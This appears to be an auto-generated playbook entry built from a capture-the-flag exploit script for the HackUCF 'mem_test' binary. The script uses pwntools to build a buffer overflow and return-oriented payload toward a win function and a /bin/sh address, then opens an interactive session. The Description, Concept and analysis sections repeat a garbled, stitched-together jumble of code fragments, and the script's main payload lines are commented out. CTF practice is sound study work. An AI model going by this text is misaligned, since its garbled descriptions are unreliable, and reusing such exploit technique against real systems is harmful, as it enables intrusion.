# mem test

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4CEE5E7B49FE4A2E`
> Repository: Adamkadaban/CTFs
> Original path: 1.CTFs/HackUCF/pwn/mem_test/exploit.py
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/HackUCF/pwn/mem_test/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** 1.CTFs
**Difficulty:** 

## Description

!/bin/python3 p = remote('ctf.hackucf.org', 9004) payload += p32(0x0804941a) payload += p32(e.sym['win_func']) payload += b'B'*4 # get to params payload += p32(binshAddress)

## Concept

!/bin/python3 p = remote('ctf.hackucf.org', 9004) payload += p32(0x0804941a) payload += p32(e.sym['win_func']) payload += b'B'*4 # get to params payload += p32(binshAddress)

## Objective

Use the documented mem test script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- mem test
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/bin/python3 p = remote('ctf.hackucf.org', 9004) payload += p32(0x0804941a) payload += p32(e.sym['win_func']) payload += b'B'*4 # get to params payload += p32(binshAddress)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: mem test

Run the documented mem test script with challenge-specific values.

```python
#!/bin/python3
from pwn import *

p = process('./mem_test')
# p = remote('ctf.hackucf.org', 9004)
e = ELF('./mem_test')
r = ROP('./mem_test')

p.recvuntil(b'-\n\n')
randString = p.recvuntil(b'\n').rstrip()

p.recvuntil(b' : ')
binshAddress = int(p.recvuntil(b'\n').rstrip(), 16)

offset = 0x2c - 0x15

payload = b'A'*offset
# payload += p32(0x0804941a)
# payload += p32(e.sym['win_func'])
# payload += b'B'*4 # get to params
# payload += p32(binshAddress)

with open('payload', 'wb') as fout:
	fout.write(payload)

p.sendline(randString)
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `1.CTFs/HackUCF/pwn/mem_test/exploit.py`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/HackUCF/pwn/mem_test/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
